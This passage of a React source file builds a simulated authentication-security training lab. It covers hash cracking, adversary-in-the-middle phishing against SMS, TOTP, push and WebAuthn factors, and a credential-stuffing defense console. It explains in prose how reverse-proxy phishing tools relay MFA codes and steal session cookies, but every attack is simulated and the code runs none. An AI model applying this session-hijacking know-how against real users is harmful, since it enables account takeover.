              </>
            ) : (
              <>
                <Play className="w-4 h-4 fill-current" />
                Simulate Offline Cracking Attack
              </>
            )}
          </button>
        </div>

        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
          {/* Fast Hash Progress */}
          <div className="bg-slate-950 border border-slate-800 rounded-lg p-4 space-y-2">
            <div className="flex items-center justify-between text-xs">
              <span className="font-mono text-slate-300">Target 1: users_v1 ({fastAlgo})</span>
              {fastCracked ? (
                <span className="px-2 py-0.5 rounded bg-rose-500/20 text-rose-300 font-mono font-bold border border-rose-500/40">
                  CRACKED ({(crackElapsedMs / 1000).toFixed(2)}s)
                </span>
              ) : (
                <span className="font-mono text-slate-400">
                  {(fastGuessesTried / 1e9).toFixed(1)}B guesses tested
                </span>
              )}
            </div>
            <div className="w-full h-2 bg-slate-900 rounded-full overflow-hidden">
              <div
                className={`h-full transition-all duration-100 ${
                  fastCracked ? 'bg-rose-500 w-full' : 'bg-amber-400'
                }`}
                style={{
                  width: fastCracked
                    ? '100%'
                    : `${Math.min(95, (fastGuessesTried / 1e11) * 100)}%`
                }}
              />
            </div>
            <p className="text-[11px] text-slate-400">
              {fastCracked
                ? `Plaintext recovered: "${password}". Both Alice and Bob are compromised.`
                : 'GPU parallel cores evaluate billions of unsalted hashes per second.'}
            </p>
          </div>

          {/* Slow KDF Progress */}
          <div className="bg-slate-950 border border-slate-800 rounded-lg p-4 space-y-2">
            <div className="flex items-center justify-between text-xs">
              <span className="font-mono text-slate-300">
                Target 2: users_v2 ({kdfAlgo} cost={costFactor})
              </span>
              {slowCracked ? (
                <span className="px-2 py-0.5 rounded bg-rose-500/20 text-rose-300 font-mono font-bold border border-rose-500/40">
                  CRACKED (Weak Password!)
                </span>
              ) : (
                <span className="font-mono text-emerald-400">
                  {slowGuessesTried.toLocaleString()} guesses tested
                </span>
              )}
            </div>
            <div className="w-full h-2 bg-slate-900 rounded-full overflow-hidden">
              <div
                className={`h-full transition-all duration-100 ${
                  slowCracked ? 'bg-rose-500' : 'bg-emerald-500'
                }`}
                style={{
                  width: slowCracked
                    ? '100%'
                    : `${Math.min(18, Math.max(2, (slowGuessesTried / 50000) * 100))}%`
                }}
              />
            </div>
            <p className="text-[11px] text-slate-400">
              {slowCracked
                ? 'Even with slow KDFs, breached/dictionary passwords fall quickly. Combine slow KDFs with breach checks & length!'
                : 'Intentional computational friction throttles GPU throughput by orders of magnitude.'}
            </p>
          </div>
        </div>
      </div>
    </div>
  );
}

// ============================================================================
// MODULE 2: MFA & ADVERSARY-IN-THE-MIDDLE (AiTM) PHISHING SIMULATOR
// ============================================================================

function ModuleTwoMfaSimulator({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  const [selectedMfa, setSelectedMfa] = useState<MfaMethod>('totp');
  const [targetDomain, setTargetDomain] = useState<'phishing' | 'legitimate'>('phishing');
  const [simStep, setSimStep] = useState<'idle' | 'credentials_sent' | 'mfa_sent' | 'complete'>('idle');
  const [pushNumberApproved, setPushNumberApproved] = useState<boolean>(true);

  const [totpSecondsLeft, setTotpSecondsLeft] = useState<number>(24);
  const [totpCode, setTotpCode] = useState<string>('482 919');

  useEffect(() => {
    const updateTotp = () => {
      const epochSec = Math.floor(Date.now() / 1000);
      const rem = 30 - (epochSec % 30);
      setTotpSecondsLeft(rem);
      const slice = Math.floor(epochSec / 30);
      const codeNum = ((slice * 7919 + 104729) % 900000) + 100000;
      const str = codeNum.toString();
      setTotpCode(`${str.slice(0, 3)} ${str.slice(3)}`);
    };
    updateTotp();
    const timer = setInterval(updateTotp, 1000);
    return () => clearInterval(timer);
  }, []);

  useEffect(() => {
    setSimStep('idle');
  }, [selectedMfa, targetDomain, pushNumberApproved]);

  const isPhishingDomain = targetDomain === 'phishing';
  const activeUrl = isPhishingDomain
    ? 'https://auth-lab-sso.example/login'
    : 'https://sso.auth-lab.local/login';

  const outcome = useMemo(() => {
    if (!isPhishingDomain) {
      return {
        compromised: false,
        title: 'Legitimate Session Established',
        summary: 'User connected directly to sso.auth-lab.local with valid MFA. No proxy present.',
        packetNote: 'Direct TLS connection to real SSO server.'
      };
    }

    switch (selectedMfa) {
      case 'sms':
        return {
          compromised: true,
          title: 'SESSION HIJACKED (SMS OTP Relayed)',
          summary:
            'The AiTM reverse proxy forwarded the username, password, and 6-digit SMS code to sso.auth-lab.local in real time and stole the authenticated session cookie.',
          packetNote: 'Attacker proxy captured SMS OTP + Session Cookie!'
        };
      case 'totp':
        return {
          compromised: true,
          title: 'SESSION HIJACKED (TOTP Relayed Within 30s Window)',
          summary:
            'Even though TOTP codes expire every 30 seconds, the automated AiTM proxy relayed the code in <200ms to the real server and extracted the valid session token.',
          packetNote: `TOTP code (${totpCode}) relayed in 140ms -> Session Cookie stolen!`
        };
      case 'push':
        if (pushNumberApproved) {
          return {
            compromised: true,
            title: 'SESSION HIJACKED (Number-Matching Relayed)',
            summary:
              'The attacker proxy displayed the real server’s matching number ("42") on the spoofed page. The tricked user tapped "42" on their phone, granting the attacker a valid session.',
            packetNote: 'Push challenge "42" proxied & approved -> Session Cookie stolen!'
          };
        } else {
          return {
            compromised: false,
            title: 'ATTACK MITIGATED (User Rejected Suspicious Prompt)',
            summary:
              'Because the user noticed the unfamiliar login location/domain and declined the push prompt, the session was not issued.',
            packetNote: 'User denied MFA push -> Upstream login aborted.'
          };
        }
      case 'webauthn':
        return {
          compromised: false,
          title: 'ATTACK CRYPTOGRAPHICALLY BLOCKED (Origin Mismatch)',
          summary:
            'The browser’s WebAuthn API signed the challenge with origin "https://auth-lab-sso.example". The real SSO server rejected the signature because it strictly requires "https://sso.auth-lab.local".',
          packetNote:
            'WebAuthn clientDataJSON.origin ("auth-lab-sso.example") != "sso.auth-lab.local" -> REJECTED!'
        };
    }
  }, [isPhishingDomain, selectedMfa, pushNumberApproved, totpCode]);

  const runLoginSimulation = () => {
    setSimStep('credentials_sent');
    setTimeout(() => {
      setSimStep('mfa_sent');
    }, 650);
    setTimeout(() => {
      setSimStep('complete');
      if (isPhishingDomain) {
        if (outcome.compromised) {
          onMarkProgress('module2TestedPhish');
        } else if (selectedMfa === 'webauthn') {
          onMarkProgress('module2BlockedWithFido');
        }
      }
    }, 1350);
  };

  const mfaOptions: {
    id: MfaMethod;
    name: string;
    resistance: string;
    badgeColor: string;
    desc: string;
  }[] = [
    {
      id: 'sms',
      name: '1. SMS One-Time Code',
      resistance: 'Low Phishing Resistance',
      badgeColor: 'text-rose-400 bg-rose-500/10 border-rose-500/30',
      desc: 'Vulnerable to SIM swap, telecom interception, and real-time AiTM proxies.'
    },
    {
      id: 'totp',
      name: '2. TOTP Authenticator App',
      resistance: 'Medium (Relayable)',
      badgeColor: 'text-amber-400 bg-amber-500/10 border-amber-500/30',
      desc: '6-digit rolling code rotates every 30s, but lacks cryptographic domain binding.'
    },
    {
      id: 'push',
      name: '3. Push + Number Matching',
      resistance: 'Medium-High',
      badgeColor: 'text-cyan-400 bg-cyan-500/10 border-cyan-500/30',
      desc: 'Stops blind MFA fatigue, but proxies can still relay the matching digits to users.'
    },
    {
      id: 'webauthn',
      name: '4. FIDO2 / WebAuthn Passkey',
      resistance: 'High (Phishing-Resistant)',
      badgeColor: 'text-emerald-400 bg-emerald-500/10 border-emerald-500/30',
      desc: 'Hardware/platform key signs a challenge bound strictly to the verified TLS origin.'
    }
  ];

  return (
    <div className="space-y-6">
      {/* MODULE HEADER */}
      <div className="bg-slate-900/90 border border-slate-800 rounded-xl p-4 sm:p-5 flex flex-col lg:flex-row lg:items-center justify-between gap-4">
        <div className="space-y-1">
          <div className="flex items-center gap-2 text-cyan-400 text-xs font-mono uppercase tracking-wider">
            <ArrowLeftRight className="w-4 h-4" />
            <span>Module 02 // Multifactor Authentication &amp; Reverse-Proxy Phishing</span>
          </div>
          <h2 className="text-lg sm:text-xl font-bold text-white">
            Adversary-in-the-Middle (AiTM) Phishing Simulator
          </h2>
          <p className="text-xs sm:text-sm text-slate-400 max-w-3xl">
            Test why traditional MFA codes (SMS, TOTP, Push) can be bypassed by real-time reverse proxies like Evilginx, and observe how <span className="text-emerald-300 font-semibold">FIDO2 / WebAuthn</span> blocks lookalike domains via origin binding.
          </p>
        </div>

        {/* Checklist */}
        <div className="bg-slate-950/90 border border-slate-800 rounded-lg p-3 space-y-1.5 min-w-[275px]">
          <div className="text-[11px] font-semibold uppercase tracking-wider text-slate-400">
            Module Objectives
          </div>
          <div className="flex items-center gap-2 text-xs">
            {progress.module2TestedPhish ? (
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
            ) : (
              <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
            )}
            <span className={progress.module2TestedPhish ? 'text-slate-200' : 'text-slate-400'}>
              Observe AiTM relay compromise (SMS/TOTP/Push)
            </span>
          </div>
          <div className="flex items-center gap-2 text-xs">
            {progress.module2BlockedWithFido ? (
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
            ) : (
              <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
            )}
            <span className={progress.module2BlockedWithFido ? 'text-slate-200' : 'text-slate-400'}>
              Block AiTM attack using FIDO2 / WebAuthn
            </span>
          </div>
        </div>
      </div>

      {/* MFA FACTOR SELECTOR CARDS */}
      <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-3">
        {mfaOptions.map((opt) => {
          const active = selectedMfa === opt.id;
          return (
            <button
              key={opt.id}
              onClick={() => setSelectedMfa(opt.id)}
              className={`text-left p-4 rounded-xl border transition-all flex flex-col justify-between gap-2 ${
                active
                  ? 'bg-slate-800/90 border-cyan-400 shadow-lg shadow-cyan-500/10'
                  : 'bg-slate-900 border-slate-800 hover:border-slate-700'
              }`}
            >
              <div className="space-y-1.5">
                <div className="font-bold text-xs sm:text-sm text-white">{opt.name}</div>
                <span
                  className={`inline-block px-2 py-0.5 text-[10px] font-mono rounded border ${opt.badgeColor}`}
                >
                  {opt.resistance}
                </span>
              </div>
              <p className="text-[11px] text-slate-400 leading-relaxed">{opt.desc}</p>
            </button>
          );
        })}
      </div>

      {/* SPLIT-SCREEN INTERACTIVE SIMULATION: BROWSER -> PROXY -> REAL SSO */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-5 items-stretch">
        {/* LEFT: VICTIM / USER BROWSER */}
        <div className="lg:col-span-4 bg-slate-900 border border-slate-800 rounded-xl overflow-hidden flex flex-col">
          <div className="bg-slate-950 border-b border-slate-800 px-3.5 py-2.5 flex items-center justify-between gap-2">
            <div className="flex items-center gap-1.5">
              <span className="w-2.5 h-2.5 rounded-full bg-rose-500/80" />
              <span className="w-2.5 h-2.5 rounded-full bg-amber-500/80" />
              <span className="w-2.5 h-2.5 rounded-full bg-emerald-500/80" />
              <span className="text-[11px] font-mono text-slate-400 ml-1">User Browser</span>
            </div>

            <div className="flex items-center bg-slate-900 rounded p-0.5 border border-slate-800 text-[10px] font-mono">
              <button
                onClick={() => setTargetDomain('phishing')}
                className={`px-2 py-0.5 rounded ${
                  isPhishingDomain
                    ? 'bg-rose-500/20 text-rose-300 border border-rose-500/40'
                    : 'text-slate-400'
                }`}
              >
                Spoofed Link
              </button>
              <button
                onClick={() => setTargetDomain('legitimate')}
                className={`px-2 py-0.5 rounded ${
                  !isPhishingDomain
                    ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                    : 'text-slate-400'
                }`}
              >
                Real Bookmark
              </button>
            </div>
          </div>

          <div className="px-3.5 py-2 bg-slate-950/60 border-b border-slate-800">
            <div
              className={`flex items-center gap-2 px-2.5 py-1.5 rounded-md border font-mono text-xs ${
                isPhishingDomain
                  ? 'bg-rose-950/20 border-rose-500/40 text-rose-300'
                  : 'bg-emerald-950/20 border-emerald-500/40 text-emerald-300'
              }`}
            >
              <Lock className="w-3.5 h-3.5 shrink-0" />
              <span className="truncate">{activeUrl}</span>
            </div>
            <div className="text-[10px] text-slate-500 mt-1">
              {isPhishingDomain
                ? 'Lookalike domain obtained via spear-phishing email (valid TLS cert, wrong domain!).'
                : 'Verified corporate SSO domain (sso.auth-lab.local).'}
            </div>
          </div>

          <div className="p-4 space-y-3 flex-1 flex flex-col justify-between">
            <div className="space-y-3">
              <div className="grid grid-cols-2 gap-2 text-xs font-mono">
                <div className="bg-slate-950 border border-slate-800 rounded px-2.5 py-1.5">
                  <div className="text-[10px] text-slate-500">Username</div>
                  <div className="text-slate-200">alice@auth-lab.local</div>
                </div>
                <div className="bg-slate-950 border border-slate-800 rounded px-2.5 py-1.5">
                  <div className="text-[10px] text-slate-500">Password</div>
                  <div className="text-slate-200">••••••••••••</div>
                </div>
              </div>

              <div className="bg-slate-950 border border-slate-800 rounded-lg p-3 space-y-2">
                {selectedMfa === 'sms' && (
                  <div className="flex items-center justify-between">
                    <div>
                      <div className="text-[11px] text-slate-400">SMS Verification Code</div>
                      <div className="font-mono text-base font-bold text-cyan-300">739 104</div>
                    </div>
                    <Smartphone className="w-5 h-5 text-slate-500" />
                  </div>
                )}

                {selectedMfa === 'totp' && (
                  <div className="space-y-1.5">
                    <div className="flex items-center justify-between">
                      <div>
                        <div className="text-[11px] text-slate-400">
                          Authenticator App (TOTP)
                        </div>
                        <div className="font-mono text-base font-bold text-amber-300">
                          {totpCode}
                        </div>
                      </div>
                      <div className="text-right font-mono">
                        <div className="text-xs font-bold text-slate-200">{totpSecondsLeft}s</div>
                        <div className="text-[10px] text-slate-500">window</div>
                      </div>
                    </div>
                    <div className="w-full h-1.5 bg-slate-900 rounded-full overflow-hidden">
                      <div
                        className="h-full bg-amber-400 transition-all duration-1000"
                        style={{ width: `${(totpSecondsLeft / 30) * 100}%` }}
                      />
                    </div>
                  </div>
                )}

                {selectedMfa === 'push' && (
                  <div className="space-y-2">
                    <div className="flex items-center justify-between">
                      <span className="text-[11px] text-slate-300">
                        Approve Push Number <strong className="text-cyan-300 font-mono">[ 42 ]</strong>?
                      </span>
                      <label className="flex items-center gap-1.5 text-[11px] text-slate-300 cursor-pointer">
                        <input
                          type="checkbox"
                          checked={pushNumberApproved}
                          onChange={(e) => setPushNumberApproved(e.target.checked)}
                          className="accent-cyan-400"
                        />
                        User Taps 42
                      </label>
                    </div>
                  </div>
                )}

                {selectedMfa === 'webauthn' && (
                  <div className="space-y-1">
                    <div className="text-[11px] text-emerald-300 font-semibold flex items-center gap-1.5">
                      <Key className="w-3.5 h-3.5" />
                      WebAuthn Navigator Credential Assertion
                    </div>
                    <div className="font-mono text-[10px] text-slate-400 bg-slate-900 p-2 rounded border border-slate-800">
                      origin: &quot;{isPhishingDomain ? 'https://auth-lab-sso.example' : 'https://sso.auth-lab.local'}&quot;
                    </div>
                  </div>
                )}
              </div>
            </div>

            <button
              onClick={runLoginSimulation}
              className="w-full py-2.5 px-4 rounded-lg bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-bold text-xs sm:text-sm flex items-center justify-center gap-2 transition-colors shadow-lg shadow-cyan-500/20"
            >
              <Play className="w-4 h-4 fill-current" />
              Submit Login &amp; MFA Factor
            </button>
          </div>
        </div>

        {/* CENTER: LIVE PACKET / AiTM PROXY RELAY VISUALIZER */}
        <div className="lg:col-span-4 bg-slate-900 border border-slate-800 rounded-xl p-4 flex flex-col justify-between space-y-4">
          <div className="flex items-center justify-between border-b border-slate-800 pb-2.5">
            <span className="font-mono text-xs font-bold uppercase tracking-wider text-slate-300 flex items-center gap-2">
              <Globe className="w-4 h-4 text-amber-400" />
              Network &amp; Proxy Relay Inspector
            </span>
            <span
              className={`text-[10px] font-mono px-2 py-0.5 rounded ${
                isPhishingDomain
                  ? 'bg-rose-500/10 text-rose-300 border border-rose-500/30'
                  : 'bg-emerald-500/10 text-emerald-300 border border-emerald-500/30'
              }`}
            >
              {isPhishingDomain ? 'AiTM PROXY ACTIVE' : 'DIRECT TLS'}
            </span>
          </div>

          <div className="space-y-3 my-auto">
            <div
              className={`p-3 rounded-lg border transition-all ${
                simStep !== 'idle'
                  ? 'bg-slate-950 border-cyan-500/40'
                  : 'bg-slate-950/40 border-slate-800 opacity-60'
              }`}
            >
              <div className="flex items-center justify-between text-[11px] font-mono">
                <span className="text-cyan-300">1. POST /auth/password</span>
                <ArrowRight className="w-3.5 h-3.5 text-slate-400" />
              </div>
              <div className="text-[11px] text-slate-400 mt-1">
                {isPhishingDomain
                  ? 'Attacker proxy intercepts password & relays upstream to real SSO.'
                  : 'Sent directly to sso.auth-lab.local.'}
              </div>
            </div>

            <div
              className={`p-3 rounded-lg border transition-all ${
                simStep === 'mfa_sent' || simStep === 'complete'
                  ? 'bg-slate-950 border-amber-500/40'
                  : 'bg-slate-950/40 border-slate-800 opacity-60'
              }`}
            >
              <div className="flex items-center justify-between text-[11px] font-mono">
                <span className="text-amber-300">2. POST /auth/mfa ({selectedMfa.toUpperCase()})</span>
                <ArrowRight className="w-3.5 h-3.5 text-slate-400" />
              </div>
              <div className="text-[11px] text-slate-300 mt-1 font-mono">
                {simStep === 'idle' || simStep === 'credentials_sent'
                  ? 'Awaiting MFA assertion...'
                  : outcome.packetNote}
              </div>
            </div>

            <div
              className={`p-3 rounded-lg border transition-all ${
                simStep === 'complete'
                  ? outcome.compromised
                    ? 'bg-rose-950/30 border-rose-500/50'
                    : 'bg-emerald-950/30 border-emerald-500/50'
                  : 'bg-slate-950/40 border-slate-800 opacity-60'
              }`}
            >
              <div className="flex items-center justify-between text-[11px] font-mono">
                <span className={outcome.compromised ? 'text-rose-300' : 'text-emerald-300'}>
                  3. Set-Cookie: sso_session
                </span>
                {simStep === 'complete' &&
                  (outcome.compromised ? (
                    <Unlock className="w-3.5 h-3.5 text-rose-400" />
                  ) : (
                    <ShieldCheck className="w-3.5 h-3.5 text-emerald-400" />
                  ))}
              </div>
              <div className="text-[11px] text-slate-400 mt-1">
                {simStep !== 'complete'
                  ? 'Waiting for server verification...'
                  : outcome.compromised
                  ? 'Attacker reverse proxy stripped HttpOnly/Secure cookie for replay!'
                  : isPhishingDomain
                  ? 'No session issued. Signature verification failed.'
                  : 'Valid session issued exclusively to legitimate client.'}
              </div>
            </div>
          </div>

          <div className="text-[11px] text-slate-500 bg-slate-950/80 border border-slate-800 rounded p-2.5">
            <strong>Key Concept:</strong> Phishing resistance requires the authenticator itself to verify the cryptographic origin—not human visual inspection.
          </div>
        </div>

        {/* RIGHT: REAL SSO SERVER & SECURITY VERDICT */}
        <div className="lg:col-span-4 bg-slate-900 border border-slate-800 rounded-xl p-4 flex flex-col justify-between space-y-4">
          <div className="flex items-center justify-between border-b border-slate-800 pb-2.5">
            <span className="font-mono text-xs font-bold uppercase tracking-wider text-slate-300 flex items-center gap-2">
              <Server className="w-4 h-4 text-cyan-400" />
              Real SSO Server (sso.auth-lab.local)
            </span>
          </div>

          {simStep !== 'complete' ? (
            <div className="my-auto text-center space-y-2 py-8">
              <Shield className="w-10 h-10 text-slate-700 mx-auto" />
              <div className="text-xs font-mono text-slate-400">
                Click &quot;Submit Login &amp; MFA Factor&quot; to execute authentication flow.
              </div>
            </div>
          ) : (
            <div
              className={`my-auto rounded-xl border p-4 space-y-3 ${
                outcome.compromised
                  ? 'bg-rose-950/25 border-rose-500/40'
                  : 'bg-emerald-950/25 border-emerald-500/40'
              }`}
            >
              <div className="flex items-start gap-2.5">
                {outcome.compromised ? (
                  <ShieldAlert className="w-6 h-6 text-rose-400 shrink-0 mt-0.5" />
                ) : (
                  <ShieldCheck className="w-6 h-6 text-emerald-400 shrink-0 mt-0.5" />
                )}
                <div>
                  <h4
                    className={`font-bold text-sm ${
                      outcome.compromised ? 'text-rose-300' : 'text-emerald-300'
                    }`}
                  >
                    {outcome.title}
                  </h4>
                  <p className="text-xs text-slate-300 mt-1.5 leading-relaxed">
                    {outcome.summary}
                  </p>
                </div>
              </div>

              <div className="bg-slate-950/90 border border-slate-800 rounded-lg p-2.5 font-mono text-[11px] space-y-1">
                <div className="text-slate-500">SSO Audit Telemetry:</div>
                <div className="text-slate-300">
                  factor={selectedMfa} | expected_origin=sso.auth-lab.local
                </div>
                <div className={outcome.compromised ? 'text-rose-400' : 'text-emerald-400'}>
                  result={outcome.compromised ? 'SESSION_COMPROMISED_VIA_PROXY' : 'SECURE_VERIFIED'}
                </div>
              </div>
            </div>
          )}

          <div className="text-[11px] text-slate-400 border-t border-slate-800 pt-2.5">
            Tip: Compare <span className="text-amber-300 font-mono">TOTP</span> vs{' '}
            <span className="text-emerald-300 font-mono">FIDO2 / WebAuthn</span> on the Spoofed Link to see the origin check in action.
          </div>
        </div>
      </div>
    </div>
  );
}

// ============================================================================
// MODULE 3: CREDENTIAL STUFFING & RATE-LIMITING SOC CONSOLE
// ============================================================================

function ModuleThreeSocConsole({
  progress,
  onMarkProgress
}: {
  progress: LabCompletionState;
  onMarkProgress: (key: keyof LabCompletionState) => void;
}) {
  // Policy Controls
  const [breachCheckEnabled, setBreachCheckEnabled] = useState<boolean>(false);
  const [throttlingPolicy, setThrottlingPolicy] = useState<'none' | 'hard_lockout' | 'progressive'>(
    'none'
  );
  const [riskStepUpEnabled, setRiskStepUpEnabled] = useState<boolean>(false);

  // Live Attack Burst State
  const [isStuffingActive, setIsStuffingActive] = useState<boolean>(false);
  const [totalRequests, setTotalRequests] = useState<number>(0);
  const [blockedCount, setBlockedCount] = useState<number>(0);
  const [compromisedCount, setCompromisedCount] = useState<number>(0);
  const [travelerStatus, setTravelerStatus] = useState<
    'idle' | 'allowed' | 'stepup_verified' | 'locked_out_dos'
  >('idle');

  const [logs, setLogs] = useState<LogEntry[]>([
    {
      id: 'init-1',
      timestamp: '10:40:58Z',
      method: 'POST',
      endpoint: '/login',
      user: 'alice',
      ip: '192.0.2.15',
      status: 200,
      reason: 'authenticated_fido2',
      category: 'legit_ok'
    }
  ]);

  const attackTimerRef = useRef<number | null>(null);
  const userSeqRef = useRef<number>(1);

  const pushLog = (entry: Omit<LogEntry, 'id' | 'timestamp'>) => {
    const ts = new Date().toISOString().split('T')[1].slice(0, 8) + 'Z';
    setLogs((prev) => [
      {
        ...entry,
        id: `${Date.now()}-${Math.random().toString(36).slice(2, 6)}`,
        timestamp: ts
      },
      ...prev.slice(0, 39)
    ]);
  };

  // Simulated Credential Stuffing Botnet Burst
  useEffect(() => {
    if (!isStuffingActive) {
      if (attackTimerRef.current) clearInterval(attackTimerRef.current);
      return;
    }

    attackTimerRef.current = window.setInterval(() => {
      const idx = userSeqRef.current++;
      const username = `u${idx.toString().padStart(3, '0')}`;
      const attackerIp = idx % 3 === 0 ? '198.51.100.44' : '203.0.113.88';
      const hasReusedBreachedPassword = idx % 7 === 0;

      setTotalRequests((c) => c + 1);

      if (breachCheckEnabled && hasReusedBreachedPassword) {
        setBlockedCount((c) => c + 1);
        onMarkProgress('module3MitigatedAttack');
        pushLog({
          method: 'POST',
          endpoint: '/login',
          user: username,
          ip: attackerIp,
          status: 403,
          reason: 'k_anonymity_breached_password_reset_required',
          category: 'blocked'
        });
        return;
      }

      if (throttlingPolicy === 'progressive' && idx > 4) {
        setBlockedCount((c) => c + 1);
        onMarkProgress('module3MitigatedAttack');
        pushLog({
          method: 'POST',
          endpoint: '/login',
          user: username,
          ip: attackerIp,
          status: 429,
          reason: 'rate_limited_exponential_backoff',
          category: 'blocked'
        });
        return;
      }

      if (throttlingPolicy === 'hard_lockout' && idx > 5) {
        setBlockedCount((c) => c + 1);
        onMarkProgress('module3MitigatedAttack');
        pushLog({
          method: 'POST',
          endpoint: '/login',
          user: username,
          ip: attackerIp,
          status: 423,
          reason: 'account_hard_locked_30m',
          category: 'blocked'
        });
        return;
      }

      if (hasReusedBreachedPassword) {
        if (riskStepUpEnabled) {
          setBlockedCount((c) => c + 1);
          onMarkProgress('module3MitigatedAttack');
          pushLog({
            method: 'POST',
            endpoint: '/login',
            user: username,
            ip: attackerIp,
            status: 401,
            reason: 'anomalous_asn_stepup_mfa_failed',
            category: 'stepup'
          });
        } else {
          setCompromisedCount((c) => c + 1);
          pushLog({
            method: 'POST',
            endpoint: '/login',
            user: username,
            ip: attackerIp,
            status: 200,
            reason: 'CREDENTIAL_STUFFING_ACCOUNT_TAKEOVER',
            category: 'compromised'
          });
        }
      } else {
        setBlockedCount((c) => c + 1);
        pushLog({
          method: 'POST',
          endpoint: '/login',
          user: username,
          ip: attackerIp,
          status: 401,
          reason: 'invalid_credentials',
          category: 'blocked'
        });
      }
    }, 320);

    return () => {
      if (attackTimerRef.current) clearInterval(attackTimerRef.current);
    };
  }, [isStuffingActive, breachCheckEnabled, throttlingPolicy, riskStepUpEnabled]);

  // Simulate Legitimate Employee Traveling Abroad
  const simulateTravelingEmployeeLogin = () => {
    setTotalRequests((c) => c + 1);

    if (throttlingPolicy === 'hard_lockout') {
      setTravelerStatus('locked_out_dos');
      pushLog({
        method: 'POST',
        endpoint: '/login',
        user: 'alice (traveling)',
        ip: '185.220.101.9',
        status: 423,
        reason: 'DENIAL_OF_SERVICE_ACCOUNT_LOCKED_BY_BOTNET',
        category: 'legit_dos'
      });
      return;
    }

    if (riskStepUpEnabled) {
      setTravelerStatus('stepup_verified');
      onMarkProgress('module3ProtectedTraveler');
      pushLog({
        method: 'POST',
        endpoint: '/login',
        user: 'alice (traveling)',
        ip: '185.220.101.9',
        status: 200,
        reason: 'new_geo_stepup_webauthn_passed',
        category: 'stepup'
      });
    } else {
      setTravelerStatus('allowed');
      onMarkProgress('module3ProtectedTraveler');
      pushLog({
        method: 'POST',
        endpoint: '/login',
        user: 'alice (traveling)',
        ip: '185.220.101.9',
        status: 200,
        reason: 'authenticated_no_lockout_dos',
        category: 'legit_ok'
      });
    }
  };

  const resetSocMetrics = () => {
    setIsStuffingActive(false);
    setTotalRequests(0);
    setBlockedCount(0);
    setCompromisedCount(0);
    setTravelerStatus('idle');
    userSeqRef.current = 1;
    setLogs([]);
  };

  return (
    <div className="space-y-6">
      {/* MODULE HEADER */}
      <div className="bg-slate-900/90 border border-slate-800 rounded-xl p-4 sm:p-5 flex flex-col lg:flex-row lg:items-center justify-between gap-4">
        <div className="space-y-1">
          <div className="flex items-center gap-2 text-cyan-400 text-xs font-mono uppercase tracking-wider">
            <Activity className="w-4 h-4" />
            <span>Module 03 // Automated Credential Attacks &amp; Adaptive Defenses</span>
          </div>
          <h2 className="text-lg sm:text-xl font-bold text-white">
            Credential Stuffing &amp; Rate-Limiting SOC Console
          </h2>
          <p className="text-xs sm:text-sm text-slate-400 max-w-3xl">
            Defend <code className="text-cyan-300">POST /login</code> against automated credential stuffing bursts without causing Denial-of-Service (DoS) lockouts for legitimate employees traveling abroad.
          </p>
        </div>

        {/* Checklist */}
        <div className="bg-slate-950/90 border border-slate-800 rounded-lg p-3 space-y-1.5 min-w-[280px]">
          <div className="text-[11px] font-semibold uppercase tracking-wider text-slate-400">
            Module Objectives
          </div>
          <div className="flex items-center gap-2 text-xs">
            {progress.module3MitigatedAttack ? (
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
            ) : (
              <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
            )}
            <span className={progress.module3MitigatedAttack ? 'text-slate-200' : 'text-slate-400'}>
              Mitigate credential stuffing burst with defenses
            </span>
          </div>
          <div className="flex items-center gap-2 text-xs">
            {progress.module3ProtectedTraveler ? (
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0" />
            ) : (
              <div className="w-4 h-4 rounded-full border border-slate-600 shrink-0" />
            )}
            <span className={progress.module3ProtectedTraveler ? 'text-slate-200' : 'text-slate-400'}>
              Allow traveling employee without lockout DoS
            </span>
          </div>
        </div>
      </div>

      {/* DEFENSE POLICY CONTROLS & TRAFFIC GENERATORS */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
        {/* LEFT: POLICY CONFIGURATION */}
        <div className="lg:col-span-5 bg-slate-900 border border-slate-800 rounded-xl p-5 space-y-4">
          <div className="flex items-center justify-between border-b border-slate-800 pb-3">
            <h3 className="text-sm font-bold text-white flex items-center gap-2">
              <Shield className="w-4 h-4 text-emerald-400" />
              Authentication Endpoint Hardening Policy
            </h3>
          </div>

          {/* Control 1: k-Anonymity Breach Screening */}
          <div className="bg-slate-950/80 border border-slate-800 rounded-lg p-3.5 space-y-1.5">
            <div className="flex items-center justify-between">
              <span className="text-xs font-bold text-slate-200 flex items-center gap-1.5">
                <Database className="w-3.5 h-3.5 text-cyan-400" />
                1. Compromised-Password Screening (k-Anonymity)
              </span>
              <button
                onClick={() => setBreachCheckEnabled(!breachCheckEnabled)}
                className={`px-2.5 py-1 rounded text-xs font-mono font-semibold transition-colors ${
                  breachCheckEnabled
                    ? 'bg-emerald-500/20 text-emerald-300 border border-emerald-500/40'
                    : 'bg-slate-800 text-slate-400 border border-slate-700'
                }`}
              >
                {breachCheckEnabled ? 'ENABLED' : 'OFF'}
              </button>
            </div>
            <p className="text-[11px] text-slate-400">
              Checks SHA-1 5-char hash prefixes against known breach corpuses to block reused leaked passwords.
            </p>
          </div>

          {/* Control 2: Throttling / Lockout Strategy */}
          <div className="bg-slate-950/80 border border-slate-800 rounded-lg p-3.5 space-y-2">
            <div className="text-xs font-bold text-slate-200 flex items-center gap-1.5">
              <Zap className="w-3.5 h-3.5 text-amber-400" />
              2. Brute-Force &amp; Rate-Limiting Strategy
            </div>
            <div className="grid grid-cols-3 gap-1.5">
              {[
                { id: 'none', label: 'None (Open)' },
                { id: 'hard_lockout', label: 'Hard Lockout' },
                { id: 'progressive', label: '429 Backoff' }
              ].map((mode) => (
                <button
                  key={mode.id}
                  onClick={() =>
                    setThrottlingPolicy(mode.id as 'none' | 'hard_lockout' | 'progressive')
                  }
                  className={`py-1.5 px-2 rounded text-[11px] font-mono border transition-colors ${
